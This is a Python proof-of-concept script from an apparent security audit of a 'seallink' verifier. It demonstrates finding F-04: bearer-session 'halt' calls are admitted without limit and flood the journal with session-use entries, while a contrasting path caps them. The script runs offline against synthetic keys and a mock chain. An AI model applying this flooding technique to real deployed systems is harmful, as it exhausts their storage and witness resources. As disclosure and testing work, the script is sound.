#!/usr/bin/env python3
"""PoC for F-04 [BLOCKER, Class I — H5-03 (Spec + Implementation)]:
Unbounded Zero-Debit agent/session op="halt" FencedJournal & CAS Witness Flooding via
verify_bearer_session:
  - D25-FIX-08 capped zero-debit agent/session op="halt" reservations in admit_and_reserve
    (tools/seallink_verifier.py:17474-17499) at max(1, starts_ceiling).
  - HOWEVER, BOTH the normative spec (SPEC-06 §2.2, PROFILE-agent-v1 §6) AND
    verify_bearer_session (tools/seallink_verifier.py:20276-20376) / FencedJournal("session-use")
    (1786-1799) completely omit any halt cap on bearer sessions, even though agent/session has
    allows_bearer_session=True and appends a `session-use` entry to FencedJournal + remote CAS
    witness on EVERY halt call!
  - Even with starts.max == "0" (or exhausted starts), a bearer token holder can append
    unbounded session-use entries (tested: 25/25 ADMITs -> journal.pos += 25).

Runs strictly offline with strict Draft 2020-12 JSON Schema validation enabled.
"""
from __future__ import annotations

import pathlib
import sys

ROOT = pathlib.Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def mk_key(label: str) -> dict:
    sk = sl.deterministic_privkey(label)
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    op = {"kind": "key", "pk": pk33}
    spk = sl.compile_script_policy(op)[0].hex()
    return {"sk": sk, "pk33": pk33, "xonly": xonly, "owner_pol": op, "spk": spk}


def mk_sw_in(prev_txid: str, prev_vout: int, pk33: str, spk: str) -> dict:
    return {
        "prev_txid": prev_txid,
        "prev_vout": prev_vout,
        "script_sig_hex": "",
        "sequence": 0xFFFFFFFF,
        "witness": ["30440220" + "11" * 32 + "0220" + "22" * 32 + "01", pk33],
        "prevout_script_pubkey_hex": spk,
    }


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    assert v.enforce_schemas is True and v.require_jsonschema is True
    net = v.pinned_network
    genesis = v.pinned_genesis
    now = 1770000000

    k_own = mk_key("f04-own")
    k_grant = mk_key("f04-grant")
    k_rcpt = mk_key("f04-rcpt")
    k_exec_rcpt = mk_key("f04-exec-rcpt")
    k_seal = mk_key("f04-seal")
    k_cseal_a = mk_key("f04-csa")
    k_cseal_b = mk_key("f04-csb")
    k_party_b = mk_key("f04-pb")

    b100 = h32("f04-b100")
    b101 = h32("f04-b101")
    b102 = h32("f04-b102")
    b105 = h32("f04-b105")
    fund_tx = h32("f04-fund")
    reg_a_tx = h32("f04-rega")
    reg_b_tx = h32("f04-regb")
    seal_tx = h32("f04-seal-tx")
    cseal_tx = h32("f04-cseal-tx")
    itx_id = h32("f04-itx")
    aa_tx = h32("f04-aa")
    ab_tx = h32("f04-ab")

    reg_a = {"txid": reg_a_tx, "vout": 0}
    reg_b = {"txid": reg_b_tx, "vout": 0}
    pin_a = {"name": "id/alice", "registration": reg_a, "owner_policy": k_own["owner_pol"]}
    pin_b = {"name": "id/host", "registration": reg_b, "owner_policy": k_party_b["owner_pol"]}

    cfg_sha = h32("f04-cfg")
    target = "station:id/host:slot1"
    clause_salt = h32("f04-csalt")
    clause_obj = {
        "text": "Agent session clause with starts max=0",
        "machine_terms": {
            "config_sha256": cfg_sha,
            "capabilities": [
                {
                    "action": "agent/session",
                    "target": target,
                    "quotas": [{"kind": "seallink/count", "resource": target, "unit": "starts", "max": "0", "window": "term"}],
                }
            ],
        },
    }
    clause_comm = sl.clause_commit(clause_salt, clause_obj)
    cseal_pol = {"kind": "multisig", "m": 2, "pks": sorted([k_cseal_a["pk33"], k_cseal_b["pk33"]])}
    cseal_spk = sl.compile_script_policy(cseal_pol)[0].hex()
    contract_p = {
        "type": "seallink-contract/1",
        "network": net,
        "genesis": genesis,
        "profile": "seallink/agent-v1",
        "contract_salt": h32("f04-contract-salt"),
        "parties": [
            {"party_id": "p1", "role": "principal", "name_pin": pin_a, "signing_policy": {"m": 1, "pks": [k_grant["xonly"]]}},
            {"party_id": "p2", "role": "host", "name_pin": pin_b, "signing_policy": {"m": 1, "pks": [k_rcpt["xonly"]]}},
        ],
        "clause_commitments": [clause_comm],
        "machine_clause_indices": [0],
        "seal": {"txid": cseal_tx, "vout": 0, "script_policy": cseal_pol},
        "config_sha256": cfg_sha,
        "window": {"not_before_height": 100, "not_after_height": 1000},
    }
    contract_id = sl.object_id(contract_p)
    assent_a = sl.sign_envelope(
        {
            "type": "seallink-assent/1",
            "network": net,
            "genesis": genesis,
            "target_type": "seallink-contract/1",
            "target_id": contract_id,
            "party_id": "p1",
            "party_role": "principal",
            "issued_at": now - 2500,
            "expires_at": now + 3600,
            "nonce": h32("f04-na"),
        },
        [k_grant["sk"]],
    )
    assent_b = sl.sign_envelope(
        {
            "type": "seallink-assent/1",
            "network": net,
            "genesis": genesis,
            "target_type": "seallink-contract/1",
            "target_id": contract_id,
            "party_id": "p2",
            "party_role": "host",
            "issued_at": now - 2500,
            "expires_at": now + 3600,
            "nonce": h32("f04-nb"),
        },
        [k_rcpt["sk"]],
    )

    grant_p = {
        "type": "seallink-grant/1",
        "network": net,
        "genesis": genesis,
        "issuer": {**pin_a, "role_policy": {"m": 1, "pks": [k_grant["xonly"]]}},
        "recipient": {"mode": "key", "key": k_rcpt["xonly"]},
        "executor": {"name": "id/host", "key": k_exec_rcpt["xonly"]},
        "contract_id": contract_id,
        "not_before_height": 101,
        "not_after_height": 500,
        "recent_block": b101,
        "revocation": {
            "mode": "seal",
            "construction": "W",
            "kind": "revocable",
            "seal": {"txid": seal_tx, "vout": 0, "script_policy": k_seal["owner_pol"]},
        },
        "capabilities": [
            {
                "action": "agent/session",
                "target": target,
                "quotas": [{"kind": "seallink/count", "resource": target, "unit": "starts", "max": "0", "window": "term"}],
            }
        ],
    }
    grant_env = sl.sign_envelope(grant_p, [k_grant["sk"]])
    gid = sl.object_id(grant_p)
    iss_dig = sl.signing_digest(
        {
            "genesis": genesis,
            "grant_content_addr": sl.content_addr(grant_env),
            "grant_id": gid,
            "contract_id": contract_id,
            "type": "seallink-issuance/1",
        }
    ).hex()

    out_a = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_own["spk"]),
        name=b"id/alice",
        rand=b"\x11" * 20,
        value=sl.jcs_encode({"link": {"grant": k_grant["xonly"]}}),
    ).hex()
    out_b = sl.encode_name_output(
        "NAME_FIRSTUPDATE",
        bytes.fromhex(k_party_b["spk"]),
        name=b"id/host",
        rand=b"\x22" * 20,
        value=sl.jcs_encode({"link": {"grant": k_rcpt["xonly"]}}),
    ).hex()

    txs = {
        fund_tx: {
            "txid": fund_tx,
            "confirmed_height": 100,
            "block_hash": b100,
            "block_time": now - 3000,
            "inputs": [],
            "outputs": {
                "0": {"script_pubkey_hex": k_own["spk"], "value_sat": 10000},
                "1": {"script_pubkey_hex": k_seal["spk"], "value_sat": 10000},
                "2": {"script_pubkey_hex": k_cseal_a["spk"], "value_sat": 10000},
                "3": {"script_pubkey_hex": k_own["spk"], "value_sat": 10000},
                "4": {"script_pubkey_hex": k_party_b["spk"], "value_sat": 10000},
            },
        },
        cseal_tx: {
            "txid": cseal_tx,
            "confirmed_height": 101,
            "block_hash": b101,
            "block_time": now - 2400,
            "inputs": [mk_sw_in(fund_tx, 2, k_cseal_a["pk33"], k_cseal_a["spk"])],
            "outputs": {"0": {"script_pubkey_hex": cseal_spk, "value_sat": 1000}},
        },
        seal_tx: {
            "txid": seal_tx,
            "confirmed_height": 101,
            "block_hash": b101,
            "block_time": now - 2400,
            "inputs": [mk_sw_in(fund_tx, 1, k_seal["pk33"], k_seal["spk"])],
            "outputs": {
                "0": {"script_pubkey_hex": k_seal["spk"], "value_sat": 1000},
                "1": {"script_pubkey_hex": k_own["spk"], "value_sat": 1000},
            },
        },
        aa_tx: {
            "txid": aa_tx,
            "confirmed_height": 101,
            "block_hash": b101,
            "block_time": now - 2400,
            "inputs": [mk_sw_in(fund_tx, 3, k_own["pk33"], k_own["spk"])],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_a)).hex(), "value_sat": 0}},
            "opreturn_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_a)).hex(),
        },
        ab_tx: {
            "txid": ab_tx,
            "confirmed_height": 101,
            "block_hash": b101,
            "block_time": now - 2400,
            "inputs": [mk_sw_in(fund_tx, 4, k_party_b["pk33"], k_party_b["spk"])],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_b)).hex(), "value_sat": 0}},
            "opreturn_hex": sl.encode_opreturn(0x01, sl.content_addr(assent_b)).hex(),
        },
        itx_id: {
            "txid": itx_id,
            "confirmed_height": 102,
            "block_hash": b102,
            "block_time": now - 1800,
            "inputs": [mk_sw_in(seal_tx, 1, k_own["pk33"], k_own["spk"])],
            "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(0x01, iss_dig).hex(), "value_sat": 0}},
            "opreturn_hex": sl.encode_opreturn(0x01, iss_dig).hex(),
        },
    }
    chain = sv.ChainView(
        {
            "network": net,
            "genesis": genesis,
            "tip_height": 105,
            "tip_hash": b105,
            "tip_header_time": now - 60,
            "tip_first_sight": now - 60,
            "tip_median_time_past": now - 120,
            "now": now,
            "clock_watermark": now,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "best_header_height": 105,
            "comparison_peers": [{"healthy": True, "height": 105, "hash_at_tip": b105}],
            "observation_bracket": {
                "consistent": True,
                "start": {"height": 105, "hash": b105},
                "end": {"height": 105, "hash": b105},
            },
            "blocks": {b100: 100, b101: 101, b102: 102, b105: 105},
            "block_times": {"100": now - 3000, "101": now - 2400, "102": now - 1800, "105": now - 60},
            "txs": txs,
            "names": {
                "id/alice": {
                    "name": "id/alice",
                    "registration": reg_a,
                    "registration_height": 100,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": reg_a_tx,
                            "vout": 0,
                            "confirmed_height": 100,
                            "block_hash": b100,
                            "output_script_hex": out_a,
                            "owner_policy": k_own["owner_pol"],
                            "firstupdate_self_funded": True,
                        }
                    ],
                },
                "id/host": {
                    "name": "id/host",
                    "registration": reg_b,
                    "registration_height": 100,
                    "updates": [
                        {
                            "op": "NAME_FIRSTUPDATE",
                            "txid": reg_b_tx,
                            "vout": 0,
                            "confirmed_height": 100,
                            "block_hash": b100,
                            "output_script_hex": out_b,
                            "owner_policy": k_party_b["owner_pol"],
                            "firstupdate_self_funded": True,
                        }
                    ],
                },
            },
        }
    )
    j_scope = (net, genesis)
    ecfg = {
        "name": "id/host",
        "key": k_exec_rcpt["xonly"],
        "actions": ["agent/session"],
        "runtime_config_sha256": cfg_sha,
        "station_slot_bindings": {target: [pin_a]},
    }
    disclosed = {"0": {"clause": clause_obj, "salt_hex": clause_salt}}
    bundle = {
        "grants": [grant_env],
        "contract": contract_p,
        "contract_assents": [assent_a, assent_b],
        "assent_anchors": {"p1": aa_tx, "p2": ab_tx},
        "disclosed_clauses": disclosed,
    }

    # --- NEGATIVE CONTROL: admit_and_reserve properly caps op="halt" at max(1, 0) = 1!
    j_ar = sv.FencedJournal(h32("f04-j-ar"), chain_scope=j_scope)
    ar_verdicts = []
    for i in range(1, 4):
        inv = sl.sign_envelope(
            {
                "type": "seallink-invocation/1",
                "network": net,
                "genesis": genesis,
                "proof_path": [{"grant_id": gid, "issuance_txid": itx_id}],
                "executor": grant_p["executor"],
                "action": "agent/session",
                "target": target,
                "arguments": {"op": "halt", "session_slot": "slot1", "config_sha256": cfg_sha},
                "iat": now,
                "exp": now + 300,
                "nonce": h32(f"f04-ar-n-{i}"),
            },
            [k_rcpt["sk"]],
        )
        r = v.admit_and_reserve(inv, bundle, chain, j_ar, ecfg)
        ar_verdicts.append((r.verdict, r.refusal_code))
    assert ar_verdicts == [("ADMIT", None), ("REFUSE", "QUOTA_EXCEEDED"), ("REFUSE", "QUOTA_EXCEEDED")], ar_verdicts
    assert j_ar.pos == 1

    # --- EXPLOIT: Open bearer session (with starts.max="0"!) and flood verify_bearer_session with op="halt"!
    j_bs = sv.FencedJournal(h32("f04-j-bs"), chain_scope=j_scope)
    slot_b = h32("f04-slot-binding")
    so_env = sl.sign_envelope(
        {
            "type": "seallink-session-open/1",
            "network": net,
            "genesis": genesis,
            "op": "open",
            "proof_path": [{"grant_id": gid, "issuance_txid": itx_id}],
            "executor": grant_p["executor"],
            "slot_binding": slot_b,
            "quotas": [{"kind": "seallink/count", "resource": target, "unit": "starts", "max": "0", "window": "term"}],
            "iat": now,
            "exp": now + 300,
            "nonce": h32("f04-so-n1"),
        },
        [k_rcpt["sk"]],
    )
    r_so = v.verify_session_open(so_env, bundle, chain, j_bs, ecfg)
    assert r_so.verdict == "ADMIT", r_so
    tok = r_so.details["bearer_token"]
    pos_start = j_bs.pos

    flood_n = 25
    for _ in range(flood_n):
        r_b = v.verify_bearer_session(
            tok,
            slot_b,
            chain,
            j_bs,
            grant_env=grant_env,
            contract_env=contract_p,
            action="agent/session",
            target=target,
            arguments={"op": "halt", "session_slot": "slot1", "config_sha256": cfg_sha},
            executor_cfg=ecfg,
            disclosed_clauses=disclosed,
        )
        assert r_b.verdict == "ADMIT", f"unexpected refusal during bearer halt flood: {r_b}"

    assert j_bs.pos == pos_start + flood_n, f"expected +{flood_n} session-use writes, got {j_bs.pos - pos_start}"
    assert all(e["kind"] == "session-use" for e in j_bs.entries[pos_start:])

    print(
        f"PASS F-04: Confirmed unbounded bearer-session agent/session op='halt' journal flooding "
        f"(starts.max='0': {flood_n}/{flood_n} ADMITs, journal.pos {pos_start} -> {j_bs.pos}) + admit_and_reserve negative control."
    )


if __name__ == "__main__":
    main()
